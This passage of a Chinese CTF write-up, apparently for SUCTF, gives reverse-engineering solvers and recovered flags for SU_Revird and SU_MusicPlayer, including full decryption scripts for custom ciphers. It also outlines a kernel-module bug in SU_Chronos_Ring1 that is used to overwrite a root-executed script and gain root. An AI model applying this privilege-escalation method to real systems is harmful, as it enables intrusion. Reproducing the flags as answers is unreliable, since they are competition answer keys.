 
+
 i
)
 
&
 
0xFF

 in_sets
.
append
(
{
b 
^
 mask 
for
 b 
in
 v21_sets
[
i
]
}
)

 n_candidates 
=
 
[
]

 
for
 n 
in
 
range
(
65
)
:

 ok 
=
 
True

 
for
 i 
in
 
range
(
n
,
 
64
)
:

 
if
 
(
(
17
 
*
 i
)
 
&
 
0xFF
)
 
not
 
in
 in_sets
[
i
]
:

 ok 
=
 
False

 
break

 
if
 ok
:

 n_candidates
.
append
(
n
)

 
def
 
verify_message
(
msg
:
 
bytes
,
 n
:
 
int
)
 
-
>
 
bool
:

 v21 
=
 
bytearray
(
64
)

 
for
 i 
in
 
range
(
64
)
:

 src 
=
 msg
[
i
]
 
if
 i 
<
 n 
else
 
(
(
17
 
*
 i
)
 
&
 
0xFF
)

 mask 
=
 
(
ARR4
[
(
7
 
*
 i
)
 
&
 
0x3F
]
 
+
 i
)
 
&
 
0xFF

 v21
[
i
]
 
=
 src 
^
 mask
 
for
 ri 
in
 
range
(
6
)
:

 v6 
=
 ROUND_V6
[
ri
]

 
for
 j 
in
 
range
(
64
)
:

 v21
[
j
]
 
^
=
 
(
v6 
+
 j 
+
 ri
)
 
&
 
0xFF

 v21
[
j
]
 
=
 
(
(
v21
[
j
]
 
<<
 
1
)
 
|
 
(
v21
[
j
]
 
>>
 
7
)
)
 
&
 
0xFF

 v21
[
j
]
 
^
=
 SBOX_AES
[
(
v21
[
j
]
 
+
 
13
 
*
 ri
)
 
&
 
0xFF
]

 v23_fwd 
=
 
bytearray
(
64
)

 
for
 j 
in
 
range
(
64
)
:

 t 
=
 
(
v21
[
ARR5
[
j
]
 
&
 
0x3F
]
 
^
 ARR6
[
j 
%
 
48
]
)
 
&
 
0xFF

 v23_fwd
[
j
]
 
=
 SBOX_AES
[
t
]
 
^
 ARR4
[
j
]

 v24 
=
 
bytearray
(
64
)

 
for
 bi 
in
 
range
(
4
)
:

 words 
=
 
[
int
.
from_bytes
(
v23_fwd
[
16
 
*
 bi 
+
 
4
 
*
 i 
:
 
16
 
*
 bi 
+
 
4
 
*
 i 
+
 
4
]
,
 
'big'
)
 
for
 i 
in
 
range
(
4
)
]

 out 
=
 block_encrypt
(
words
,
 RK
,
 TABLE256
)

 
for
 i
,
 w 
in
 
enumerate
(
out
)
:

 v24
[
16
 
*
 bi 
+
 
4
 
*
 i 
:
 
16
 
*
 bi 
+
 
4
 
*
 i 
+
 
4
]
 
=
 w
.
to_bytes
(
4
,
 
'big'
)

 
return
 
bytes
(
v24
)
 
==
 TARGET64

 prefixes 
=
 
[
b'flag{'
,
 
b'SUCTF{'
]

 
for
 n 
in
 n_candidates
:

 
for
 pref 
in
 prefixes
:

 
if
 n 
<
 
len
(
pref
)
:

 
continue

 
if
 
any
(
pref
[
i
]
 
not
 
in
 in_sets
[
i
]
 
for
 i 
in
 
range
(
len
(
pref
)
)
)
:

 
continue

 cand 
=
 
bytearray
(
n
)

 
for
 i 
in
 
range
(
n
)
:

 
if
 i 
<
 
len
(
pref
)
:

 cand
[
i
]
 
=
 pref
[
i
]

 
else
:

 printable 
=
 
sorted
(
x 
for
 x 
in
 in_sets
[
i
]
 
if
 
32
 
<=
 x 
<
 
127
)

 cand
[
i
]
 
=
 printable
[
0
]
 
if
 printable 
else
 
min
(
in_sets
[
i
]
)

 
if
 verify_message
(
bytes
(
cand
)
,
 n
)
:

 
return
 
bytes
(
cand
)
.
decode
(
'ascii'
)

 
raise
 RuntimeError
(
'failed to reconstruct flag'
)

if
 __name__ 
==
 
'__main__'
:

 
print
(
'[FLAG]'
,
 solve
(
)
)
```

Flag

```text
flag{3putis6omqi3u7034722576kpze4udduejoko8zr3e6ozvp8mosm6065q1}
```

### SU_Revird

题目附件有两个文件：chal.exe 和 Revird.sys。

先看 chal.exe，很容易在一个分支里找到长度为 0x30 的异或校验，恢复出：

SUCTF{fake_flag_ohh_oh_fake_flag_oh_yeah_yeah!!}

fake flag。继续跟真正的校验分支，发现它是用一套自定义 AES 风格逻辑解密出第二阶段 PE。离线解密后得到 stage2.bin。

分析 stage2.bin 可见它会打开设备 \.\Revird，通过 DeviceIoControl 和驱动通信，并将输入经过一套块加密后与内置 64 字节目标值比较。驱动 Revird.sys 支持 0x222000，其命令 2/3/4/5/6 分别对应 SubBytes/ShiftRows/MixColumns/AddRoundKey 一类的 AES 轮操作。

关键点在于：stage2.bin 中通过异常处理器转发到真正的驱动逻辑。实现了一套魔改 AES-CBC。

继续还原后可知：

用户态有一套 key schedule

驱动也有一套 key schedule

实际轮密钥是两者逐字节异或

S-box 为自定义表

模式为 CBC，IV 固定

目标密文位于 stage2.bin 的比较常量区

按该算法逆向解密目标 64 字节密文，去掉 PKCS#7 padding，得到明文：

SUCTF{D0_y0U_unD3r5t4nd_Th15_m491c4l_435?_41218}

### SU_MusicPlayer

该程序为Electron类型的程序，使用asar工具对其进行解包得到如下文件

分析一下sumv-browser.js有混淆直接丢给AI分析内容大致流程如下

将输入转为 Uint8Array ，确保长度至少16字节。

验证前4个字节是否为魔术字 'SUMV' ，否则报错。

读取第5字节作为 version ，第7字节作为 formatCode （第6字节和后续保留）。

以小端序读取第8 11字节作为 uncompressedSize （解压后大小），第12 15字节作为 compressedSize （压缩数据大小）。

提取从偏移16开始的 compressedSize 字节作为压缩数据块。

调用 _0x5bb006 解压缩该数据块，得到 uncompressedSize 长度的中间数据。

对中间数据执行RC4解密（密钥 'SUMUSICPLAYER' ），得到最终载荷。

返回包含 version 、 formatCode 、 isValid: true 和 payload （解密后的 Uint8Array ）的对象

继续分析native-bridge.js其中有两个加密placeholderVmEncrypt是一个假的算法，真正的算法在native模块vm_encryptor.node中，通过这个napi_register_module_v1发现里面在创建函数sub_180007380这个就是我们需要逆向的关键点

读取输入并且校验传入的文件是不是一个RIFF（这个wav文件头）也就是说在Js层通过解压缩算法和RC4得到的结果就是一个wav，通过这个native层的加密得到了最后的加密文件，我们要获得wav文件的md5只需要逆Native层的加密即可

校验通过后会调用sub_180001380对其加密，加密逻辑使用VM实现较为复杂请出AI大人分析

分块方式

去掉文件头 SVE4 后，body 按 64 字节一块处理。

明文 padding 规则是 PKCS7 风格，但块大小是 64：

```python
pad 
=
 
64
 
-
 
(
len
(
data
)
 
%
 
64
)

if
 pad 
==
 
0
:

 pad 
=
 
64

data 
+=
 
bytes
(
[
pad
]
)
 
*
 pad
```

每块按大端 32 位拆成 16 个 word

每个 64-byte block 拆成：

M[0..15]

前 8 个 word 记为 L

后 8 个 word 记为 R

初始链状态

```python
INIT_STATE 
=
 
[

 
0x00010203
,
 
0x04050607
,
 
0x08090a0b
,
 
0x0c0d0e0f
,

 
0x10111213
,
 
0x14151617
,
 
0x18191a1b
,
 
0x1c1d1e1f

]
```

轮常量

```python
BASE216 
=
 
0x73756572

DELTA 
=
 
0x70336364

C1 
=
 
0x62616f7a

C2 
=
 
0x6f6e6777

C3 
=
 
0x696e6221
```

每块 4 轮

每轮先根据当前 state 派生 round key，再做可逆变换和 Feistel 混合。

轮密钥更新

```python
K
[
0
]
 
=
 
(
rol32
(
K
[
1
]
 
^
 c216
,
 
3
)
 
+
 K
[
0
]
)
 
&
 MASK
K
[
1
]
 
=
 
(
rol32
(
K
[
2
]
 
^
 K
[
0
]
,
 
5
)
 
+
 K
[
1
]
)
 
&
 MASK
K
[
2
]
 
=
 
(
rol32
(
K
[
3
]
 
^
 K
[
1
]
,
 
7
)
 
+
 K
[
2
]
)
 
&
 MASK
K
[
3
]
 
=
 
(
rol32
(
K
[
4
]
 
^
 K
[
2
]
,
 
11
)
 
+
 K
[
3
]
)
 
&
 MASK
K
[
4
]
 
=
 
(
rol32
(
K
[
5
]
 
^
 K
[
3
]
,
 
13
)
 
+
 K
[
4
]
)
 
&
 MASK
K
[
5
]
 
=
 
(
rol32
(
K
[
6
]
 
^
 K
[
4
]
,
 
17
)
 
+
 K
[
5
]
)
 
&
 MASK
K
[
6
]
 
=
 
(
rol32
(
K
[
7
]
 
^
 K
[
5
]
,
 
19
)
 
+
 K
[
6
]
)
 
&
 MASK
K
[
7
]
 
=
 
(
rol32
(
K
[
0
]
 
^
 K
[
6
]
,
 
23
)
 
+
 K
[
7
]
)
 
&
 MASK
```

派生子密钥

```python
A0 
=
 
(
K
[
0
]
 
^
 K
[
2
]
 
^
 c216
)
 
&
 MASK
A1 
=
 
(
K
[
1
]
 
^
 K
[
3
]
 
^
 
(
(
c216 
+
 C1
)
 
&
 MASK
)
)
 
&
 MASK
A2 
=
 
(
K
[
4
]
 
^
 K
[
6
]
 
^
 
(
(
c216 
+
 C2
)
 
&
 MASK
)
)
 
&
 MASK
A3 
=
 
(
K
[
5
]
 
^
 K
[
7
]
 
^
 
(
(
c216 
+
 C3
)
 
&
 MASK
)
)
 
&
 MASK

B0 
=
 
(
K
[
0
]
 
+
 K
[
4
]
)
 
&
 MASK
B1 
=
 
(
K
[
1
]
 
+
 K
[
5
]
)
 
&
 MASK
B2 
=
 
(
K
[
2
]
 
+
 K
[
6
]
)
 
&
 MASK
B3 
=
 
(
K
[
3
]
 
+
 K
[
7
]
)
 
&
 MASK

D0 
=
 
(
K
[
0
]
 
^
 K
[
5
]
)
 
&
 MASK
D1 
=
 
(
K
[
1
]
 
^
 K
[
6
]
)
 
&
 MASK
D2 
=
 
(
K
[
2
]
 
^
 K
[
7
]
)
 
&
 MASK
D3 
=
 
(
K
[
3
]
 
^
 K
[
4
]
)
 
&
 MASK
```

G 变换

对 R 按 4 组 pair 做：

```python
a1 
=
 
(
(
ror32
(
a
,
 
8
)
 
+
 b
)
 
&
 MASK
)
 
^
 A
b1 
=
 rol32
(
b
,
 
3
)
 
^
 a1
```

逆变换：

```python
b 
=
 ror32
(
b1 
^
 a1
,
 
3
)

a 
=
 rol32
(
(
(
a1 
^
 A
)
 
-
 b
)
 
&
 MASK
,
 
8
)
```

H 混合

我恢复出来的 8 个输出 word 是：

```python
f0 
=
 
(
(
(
(
R1
[
0
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
R1
[
0
]
 
>>
 
5
)
)
 
+
 R1
[
1
]
)
 
&
 MASK
f0 
=
 
(
f0 
^
 
(
(
c220 
+
 B0
)
 
&
 MASK
)
)

f0 
=
 
(
f0 
+
 
(
rol32
(
R1
[
3
]
,
 
1
)
 
^
 
(
c220 
>>
 
1
)
)
)
 
&
 MASK

f1 
=
 
(
(
(
(
R1
[
1
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
R1
[
1
]
 
>>
 
5
)
)
 
+
 R1
[
2
]
)
 
&
 MASK
f1 
=
 
(
f1 
^
 
(
(
c220 
+
 B1
)
 
&
 MASK
)
)

f1 
=
 
(
f1 
+
 
(
rol32
(
R1
[
4
]
,
 
2
)
 
^
 
(
c220 
>>
 
2
)
)
)
 
&
 MASK

f2 
=
 
(
(
(
(
R1
[
2
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
R1
[
2
]
 
>>
 
5
)
)
 
+
 R1
[
3
]
)
 
&
 MASK
f2 
=
 
(
f2 
^
 
(
(
c220 
+
 B2
)
 
&
 MASK
)
)

f2 
=
 
(
f2 
+
 
(
rol32
(
R1
[
5
]
,
 
3
)
 
^
 
(
c220 
>>
 
3
)
)
)
 
&
 MASK

f3 
=
 
(
(
(
(
R1
[
3
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
R1
[
3
]
 
>>
 
5
)
)
 
+
 R1
[
4
]
)
 
&
 MASK
f3 
=
 
(
f3 
^
 
(
(
c220 
+
 B3
)
 
&
 MASK
)
)

f3 
=
 
(
f3 
+
 
(
rol32
(
R1
[
6
]
,
 
4
)
 
^
 
(
c220 
>>
 
4
)
)
)
 
&
 MASK

f4 
=
 
(
(
(
(
R1
[
4
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
R1
[
4
]
 
>>
 
5
)
)
 
+
 R1
[
5
]
)
 
&
 MASK
f4 
=
 
(
f4 
^
 
(
(
c220 
+
 D0
)
 
&
 MASK
)
)

f4 
=
 
(
f4 
+
 
(
rol32
(
R1
[
7
]
,
 
5
)
 
^
 
(
c220 
>>
 
5
)
)
)
 
&
 MASK

f5 
=
 
(
(
(
(
R1
[
5
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
R1
[
5
]
 
>>
 
5
)
)
 
+
 R1
[
6
]
)
 
&
 MASK
f5 
=
 
(
f5 
^
 
(
(
c220 
+
 D1
)
 
&
 MASK
)
)

f5 
=
 
(
f5 
+
 
(
rol32
(
R1
[
0
]
,
 
6
)
 
^
 
(
c220 
>>
 
6
)
)
)
 
&
 MASK

f6 
=
 
(
(
(
(
R1
[
6
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
R1
[
6
]
 
>>
 
5
)
)
 
+
 R1
[
7
]
)
 
&
 MASK
f6 
=
 
(
f6 
^
 
(
(
c220 
+
 D2
)
 
&
 MASK
)
)

f6 
=
 
(
f6 
+
 
(
rol32
(
R1
[
1
]
,
 
7
)
 
^
 
(
c220 
>>
 
7
)
)
)
 
&
 MASK

f7 
=
 
(
(
(
(
R1
[
7
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
R1
[
7
]
 
>>
 
5
)
)
 
+
 R1
[
0
]
)
 
&
 MASK
f7 
=
 
(
f7 
^
 
(
(
c220 
+
 D3
)
 
&
 MASK
)
)

f7 
=
 
(
f7 
+
 
(
rol32
(
R1
[
2
]
,
 
8
)
 
^
 
(
c220 
>>
 
0
)
)
)
 
&
 MASK
```

加密轮更新

```python
R1 
=
 G
(
R
,
 A0
,
 A1
,
 A2
,
 A3
)

Fv 
=
 H
(
R1
,
 subkeys
)

newL 
=
 R1
newR 
=
 L 
^
 Fv
```

下一块链状态

每个密文块 C = L || R 生成下一块 state：

```python
state_next
[
i
]
 
=
 C
[
i
]
 
^
 C
[
i 
+
 
8
]
```

Exp:

```python
from
 pathlib 
import
 Path

import
 struct

import
 hashlib

import
 sys

MASK 
=
 
0xffffffff

BASE216 
=
 
0x73756572

DELTA 
=
 
0x70336364

C1 
=
 
0x62616f7a

C2 
=
 
0x6f6e6777

C3 
=
 
0x696e6221

INIT_STATE 
=
 
[

 
0x00010203
,
 
0x04050607
,
 
0x08090a0b
,
 
0x0c0d0e0f
,

 
0x10111213
,
 
0x14151617
,
 
0x18191a1b
,
 
0x1c1d1e1f

]

def
 
rol32
(
x
,
 n
)
:

 x 
&
=
 MASK
 n 
&
=
 
31

 
return
 
(
(
x 
<<
 n
)
 
|
 
(
x 
>>
 
(
32
 
-
 n
)
)
)
 
&
 MASK

def
 
ror32
(
x
,
 n
)
:

 x 
&
=
 MASK
 n 
&
=
 
31

 
return
 
(
(
x 
>>
 n
)
 
|
 
(
x 
<<
 
(
32
 
-
 n
)
)
)
 
&
 MASK

def
 
schedule_round
(
K
,
 c216
,
 c220
)
:

 K 
=
 K
[
:
]

 K
[
0
]
 
=
 
(
rol32
(
K
[
1
]
 
^
 c216
,
 
3
)
 
+
 K
[
0
]
)
 
&
 MASK
 K
[
1
]
 
=
 
(
rol32
(
K
[
2
]
 
^
 K
[
0
]
,
 
5
)
 
+
 K
[
1
]
)
 
&
 MASK
 K
[
2
]
 
=
 
(
rol32
(
K
[
3
]
 
^
 K
[
1
]
,
 
7
)
 
+
 K
[
2
]
)
 
&
 MASK
 K
[
3
]
 
=
 
(
rol32
(
K
[
4
]
 
^
 K
[
2
]
,
 
11
)
 
+
 K
[
3
]
)
 
&
 MASK
 K
[
4
]
 
=
 
(
rol32
(
K
[
5
]
 
^
 K
[
3
]
,
 
13
)
 
+
 K
[
4
]
)
 
&
 MASK
 K
[
5
]
 
=
 
(
rol32
(
K
[
6
]
 
^
 K
[
4
]
,
 
17
)
 
+
 K
[
5
]
)
 
&
 MASK
 K
[
6
]
 
=
 
(
rol32
(
K
[
7
]
 
^
 K
[
5
]
,
 
19
)
 
+
 K
[
6
]
)
 
&
 MASK
 K
[
7
]
 
=
 
(
rol32
(
K
[
0
]
 
^
 K
[
6
]
,
 
23
)
 
+
 K
[
7
]
)
 
&
 MASK

 A0 
=
 
(
K
[
0
]
 
^
 K
[
2
]
 
^
 c216
)
 
&
 MASK
 A1 
=
 
(
K
[
1
]
 
^
 K
[
3
]
 
^
 
(
(
c216 
+
 C1
)
 
&
 MASK
)
)
 
&
 MASK
 A2 
=
 
(
K
[
4
]
 
^
 K
[
6
]
 
^
 
(
(
c216 
+
 C2
)
 
&
 MASK
)
)
 
&
 MASK
 A3 
=
 
(
K
[
5
]
 
^
 K
[
7
]
 
^
 
(
(
c216 
+
 C3
)
 
&
 MASK
)
)
 
&
 MASK

 B0 
=
 
(
K
[
0
]
 
+
 K
[
4
]
)
 
&
 MASK
 B1 
=
 
(
K
[
1
]
 
+
 K
[
5
]
)
 
&
 MASK
 B2 
=
 
(
K
[
2
]
 
+
 K
[
6
]
)
 
&
 MASK
 B3 
=
 
(
K
[
3
]
 
+
 K
[
7
]
)
 
&
 MASK

 D0 
=
 
(
K
[
0
]
 
^
 K
[
5
]
)
 
&
 MASK
 D1 
=
 
(
K
[
1
]
 
^
 K
[
6
]
)
 
&
 MASK
 D2 
=
 
(
K
[
2
]
 
^
 K
[
7
]
)
 
&
 MASK
 D3 
=
 
(
K
[
3
]
 
^
 K
[
4
]
)
 
&
 MASK

 
return
 K
,
 
(
A0
,
 A1
,
 A2
,
 A3
,
 B0
,
 B1
,
 B2
,
 B3
,
 D0
,
 D1
,
 D2
,
 D3
,
 c220
)

def
 
round_keys_for_state
(
state
)
:

 K 
=
 state
[
:
]

 c216 
=
 BASE216
 c220 
=
 
0

 rounds 
=
 
[
]

 
for
 add216 
in
 
[
DELTA
,
 DELTA 
+
 
1
,
 DELTA 
+
 
2
,
 DELTA 
+
 
3
]
:

 c216 
=
 
(
c216 
+
 add216
)
 
&
 MASK
 c220 
=
 
(
c220 
+
 DELTA
)
 
&
 MASK
 K
,
 sub 
=
 schedule_round
(
K
,
 c216
,
 c220
)

 rounds
.
append
(
sub
)

 
return
 rounds

def
 
G
(
R
,
 A0
,
 A1
,
 A2
,
 A3
)
:

 r 
=
 
list
(
R
)

 t 
=
 
(
ror32
(
r
[
0
]
,
 
8
)
 
+
 r
[
1
]
)
 
&
 MASK
 r
[
0
]
 
=
 
(
t 
^
 A0
)
 
&
 MASK
 r
[
1
]
 
=
 
(
rol32
(
r
[
1
]
,
 
3
)
 
^
 r
[
0
]
)
 
&
 MASK

 t 
=
 
(
ror32
(
r
[
2
]
,
 
8
)
 
+
 r
[
3
]
)
 
&
 MASK
 r
[
2
]
 
=
 
(
t 
^
 A1
)
 
&
 MASK
 r
[
3
]
 
=
 
(
rol32
(
r
[
3
]
,
 
3
)
 
^
 r
[
2
]
)
 
&
 MASK

 t 
=
 
(
ror32
(
r
[
4
]
,
 
8
)
 
+
 r
[
5
]
)
 
&
 MASK
 r
[
4
]
 
=
 
(
t 
^
 A2
)
 
&
 MASK
 r
[
5
]
 
=
 
(
rol32
(
r
[
5
]
,
 
3
)
 
^
 r
[
4
]
)
 
&
 MASK

 t 
=
 
(
ror32
(
r
[
6
]
,
 
8
)
 
+
 r
[
7
]
)
 
&
 MASK
 r
[
6
]
 
=
 
(
t 
^
 A3
)
 
&
 MASK
 r
[
7
]
 
=
 
(
rol32
(
r
[
7
]
,
 
3
)
 
^
 r
[
6
]
)
 
&
 MASK

 
return
 r

def
 
G_inv
(
R1
,
 A0
,
 A1
,
 A2
,
 A3
)
:

 r 
=
 
list
(
R1
)

 b 
=
 ror32
(
r
[
1
]
 
^
 r
[
0
]
,
 
3
)

 a 
=
 rol32
(
(
(
r
[
0
]
 
^
 A0
)
 
-
 b
)
 
&
 MASK
,
 
8
)

 r
[
0
]
,
 r
[
1
]
 
=
 a
,
 b

 b 
=
 ror32
(
r
[
3
]
 
^
 r
[
2
]
,
 
3
)

 a 
=
 rol32
(
(
(
r
[
2
]
 
^
 A1
)
 
-
 b
)
 
&
 MASK
,
 
8
)

 r
[
2
]
,
 r
[
3
]
 
=
 a
,
 b

 b 
=
 ror32
(
r
[
5
]
 
^
 r
[
4
]
,
 
3
)

 a 
=
 rol32
(
(
(
r
[
4
]
 
^
 A2
)
 
-
 b
)
 
&
 MASK
,
 
8
)

 r
[
4
]
,
 r
[
5
]
 
=
 a
,
 b

 b 
=
 ror32
(
r
[
7
]
 
^
 r
[
6
]
,
 
3
)

 a 
=
 rol32
(
(
(
r
[
6
]
 
^
 A3
)
 
-
 b
)
 
&
 MASK
,
 
8
)

 r
[
6
]
,
 r
[
7
]
 
=
 a
,
 b

 
return
 r

def
 
H
(
R
,
 sub
)
:

 A0
,
 A1
,
 A2
,
 A3
,
 B0
,
 B1
,
 B2
,
 B3
,
 D0
,
 D1
,
 D2
,
 D3
,
 c220 
=
 sub
 r 
=
 R

 f0 
=
 
(
(
(
(
(
r
[
0
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
r
[
0
]
 
>>
 
5
)
)
 
+
 r
[
1
]
)
 
&
 MASK
)

 f0 
=
 
(
f0 
^
 
(
(
c220 
+
 B0
)
 
&
 MASK
)
)

 f0 
=
 
(
f0 
+
 
(
rol32
(
r
[
3
]
,
 
1
)
 
^
 
(
c220 
>>
 
1
)
)
)
 
&
 MASK

 f1 
=
 
(
(
(
(
(
r
[
1
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
r
[
1
]
 
>>
 
5
)
)
 
+
 r
[
2
]
)
 
&
 MASK
)

 f1 
=
 
(
f1 
^
 
(
(
c220 
+
 B1
)
 
&
 MASK
)
)

 f1 
=
 
(
f1 
+
 
(
rol32
(
r
[
4
]
,
 
2
)
 
^
 
(
c220 
>>
 
2
)
)
)
 
&
 MASK

 f2 
=
 
(
(
(
(
(
r
[
2
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
r
[
2
]
 
>>
 
5
)
)
 
+
 r
[
3
]
)
 
&
 MASK
)

 f2 
=
 
(
f2 
^
 
(
(
c220 
+
 B2
)
 
&
 MASK
)
)

 f2 
=
 
(
f2 
+
 
(
rol32
(
r
[
5
]
,
 
3
)
 
^
 
(
c220 
>>
 
3
)
)
)
 
&
 MASK

 f3 
=
 
(
(
(
(
(
r
[
3
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
r
[
3
]
 
>>
 
5
)
)
 
+
 r
[
4
]
)
 
&
 MASK
)

 f3 
=
 
(
f3 
^
 
(
(
c220 
+
 B3
)
 
&
 MASK
)
)

 f3 
=
 
(
f3 
+
 
(
rol32
(
r
[
6
]
,
 
4
)
 
^
 
(
c220 
>>
 
4
)
)
)
 
&
 MASK

 f4 
=
 
(
(
(
(
(
r
[
4
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
r
[
4
]
 
>>
 
5
)
)
 
+
 r
[
5
]
)
 
&
 MASK
)

 f4 
=
 
(
f4 
^
 
(
(
c220 
+
 D0
)
 
&
 MASK
)
)

 f4 
=
 
(
f4 
+
 
(
rol32
(
r
[
7
]
,
 
5
)
 
^
 
(
c220 
>>
 
5
)
)
)
 
&
 MASK

 f5 
=
 
(
(
(
(
(
r
[
5
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
r
[
5
]
 
>>
 
5
)
)
 
+
 r
[
6
]
)
 
&
 MASK
)

 f5 
=
 
(
f5 
^
 
(
(
c220 
+
 D1
)
 
&
 MASK
)
)

 f5 
=
 
(
f5 
+
 
(
rol32
(
r
[
0
]
,
 
6
)
 
^
 
(
c220 
>>
 
6
)
)
)
 
&
 MASK

 f6 
=
 
(
(
(
(
(
r
[
6
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
r
[
6
]
 
>>
 
5
)
)
 
+
 r
[
7
]
)
 
&
 MASK
)

 f6 
=
 
(
f6 
^
 
(
(
c220 
+
 D2
)
 
&
 MASK
)
)

 f6 
=
 
(
f6 
+
 
(
rol32
(
r
[
1
]
,
 
7
)
 
^
 
(
c220 
>>
 
7
)
)
)
 
&
 MASK

 f7 
=
 
(
(
(
(
(
r
[
7
]
 
<<
 
4
)
 
&
 MASK
)
 
^
 
(
r
[
7
]
 
>>
 
5
)
)
 
+
 r
[
0
]
)
 
&
 MASK
)

 f7 
=
 
(
f7 
^
 
(
(
c220 
+
 D3
)
 
&
 MASK
)
)

 f7 
=
 
(
f7 
+
 
(
rol32
(
r
[
2
]
,
 
8
)
 
^
 
(
c220 
>>
 
0
)
)
)
 
&
 MASK

 
return
 
[
f0
,
 f1
,
 f2
,
 f3
,
 f4
,
 f5
,
 f6
,
 f7
]

def
 
words_from_bytes_be
(
block
)
:

 
return
 
list
(
struct
.
unpack
(
">16I"
,
 block
)
)

def
 
bytes_from_words_be
(
words
)
:

 
return
 struct
.
pack
(
">"
 
+
 
"I"
 
*
 
len
(
words
)
,
 
*
words
)

def
 
decrypt_block
(
words16
,
 state
)
:

 L 
=
 
list
(
words16
[
:
8
]
)

 R 
=
 
list
(
words16
[
8
:
]
)

 rounds 
=
 round_keys_for_state
(
state
)

 
for
 sub 
in
 
reversed
(
rounds
)
:

 R1 
=
 L
 Fv 
=
 H
(
R1
,
 sub
)

 L_old 
=
 
[
(
r 
^
 f
)
 
&
 MASK 
for
 r
,
 f 
in
 
zip
(
R
,
 Fv
)
]

 R_old 
=
 G_inv
(
R1
,
 
*
sub
[
:
4
]
)

 L
,
 R 
=
 L_old
,
 R_old

 P 
=
 L 
+
 R
 next_state 
=
 
[
(
words16
[
i
]
 
^
 words16
[
i 
+
 
8
]
)
 
&
 MASK 
for
 i 
in
 
range
(
8
)
]

 
return
 P
,
 next_state

def
 
unpad
(
data
)
:

 
if
 
not
 data 
or
 
len
(
data
)
 
%
 
64
 
!=
 
0
:

 
raise
 ValueError
(
"bad ciphertext length"
)

 p 
=
 data
[
-
1
]

 
if
 p 
<
 
1
 
or
 p 
>
 
64
 
or
 data
[
-
p
:
]
 
!=
 
bytes
(
[
p
]
)
 
*
 p
:

 
raise
 ValueError
(
"bad padding"
)

 
return
 data
[
:
-
p
]

def
 
decrypt_bytes
(
data
)
:

 
if
 
len
(
data
)
 
%
 
64
 
!=
 
0
:

 
raise
 ValueError
(
"cipher body length must be multiple of 64"
)

 st 
=
 INIT_STATE
[
:
]

 out 
=
 
bytearray
(
)

 
for
 i 
in
 
range
(
0
,
 
len
(
data
)
,
 
64
)
:

 w 
=
 words_from_bytes_be
(
data
[
i
:
i
+
64
]
)

 p
,
 st 
=
 decrypt_block
(
w
,
 st
)

 out 
+=
 bytes_from_words_be
(
p
)

 
return
 unpad
(
bytes
(
out
)
)

def
 
main
(
)
:

 
if
 
len
(
sys
.
argv
)
 
<
 
2
:

 
print
(
f"usage: python 
{
sys
.
argv
[
0
]
}
 ddd.su_mv_enc [output.wav]"
)

 
return

 in_path 
=
 Path
(
sys
.
argv
[
1
]
)

 out_path 
=
 Path
(
sys
.
argv
[
2
]
)
 
if
 
len
(
sys
.
argv
)
 
>
 
2
 
else
 Path
(
"decrypted.wav"
)

 blob 
=
 in_path
.
read_bytes
(
)

 
if
 
not
 blob
.
startswith
(
b"SVE4"
)
:

 
raise
 ValueError
(
"bad magic, expected SVE4"
)

 wav 
=
 decrypt_bytes
(
blob
[
4
:
]
)

 out_path
.
write_bytes
(
wav
)

 md5 
=
 hashlib
.
md5
(
wav
)
.
hexdigest
(
)

 
print
(
"[+] output:"
,
 out_path
)

 
print
(
"[+] md5 :"
,
 md5
)

 
print
(
"[+] flag : SUCTF{"
 
+
 md5 
+
 
"}"
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

## PWN

### SU_Chronos_Ring1

题目在init脚本中启动了启动了一个后台死循环， 以 root 权限 每隔 3 秒执行一次 /tmp/job ， /tmp/job 是由 root 创建的，正常用户只能读不能写

```bash
echo
 
"#!/bin/sh"
 
>
 /tmp/job

echo
 
"echo 'Root helper is running safely...'"
 
>>
 /tmp/job

chmod
 
644
 /tmp/job

(

 
while
 
true
;
 
do

 /bin/sh /tmp/job 
>
 /dev/null 
2
>
&1

 
sleep
 
3

 
done

)
 
&
```

而在漏洞模块中 chronos_ioctl 实现了核心的状态机，包含了命令 4097 到 4106 ：

4097 (Init Buffer) : 分配 Buffer 结构体，并分配一页物理内存（4096字节）。

4098 (Secret Config) : 接收用户数据，进行异或运算验证： ((unsigned int)v61 ^ src ^ ((unsigned __int64)&kfree >> 4) & 0xFFFFFFFFFFFE0000LL) != 0xF372FE94F82B3C6ELL 用户必须提供特定的值，该值与内核函数 kfree 的地址相关，验证通过后置位 ctx->flags |= 1 。

4099 (Pin User Page) : 使用 pin_user_pages_fast 将用户态的一个虚拟内存页锁定在物理内存中，防止被换出，并将指针保存在 Buffer 中。置位 ctx->flags |= 2 。

4100 (Map File Cache) : 从用户态接收一个文件描述符 (FD)，通过 fget 获取 file 对象，并使用 read_cache_page 读取文件的页缓存。置位 ctx->flags |= 4 。

4101 (Create View) : 如果 ctx->flags 包含状态 2 ，则分配一个 View 结构。它根据当前状态，要么分配新内存页，要么引用已有的文件缓存页（Folio引用计数 _InterlockedIncrement ）。

4102 (Cleanup State) : 清理特定的状态，减少引用计数 ( fput , _folio_put )，清除 ctx->flags 的特定位。

4103 (Write Data) : 从用户态拷贝数据到内核 Buffer 中。包含了越界检查。

4104 (Sync View to Buffer) : 使用 _rcu_read_lock() 保护，将 View 中的数据 memcpy 拷贝回主 Buffer 中。如果是文件缓存页，调用 set_page_dirty 标记脏页以便回写。

4105 (Read State) : 将当前的内部标志位（Flags, Sizes 等状态机信息）拷贝回用户空间。

4106 (Free Buffer) : 置空 ctx 中的指针，并调用 call_rcu(..., chronos_buf_rcu_cb) 进行异步的垃圾回收

我们可以利用漏洞模块来改写只读文件 /tmp/job ，使其以root权限执行我们的恶意脚本

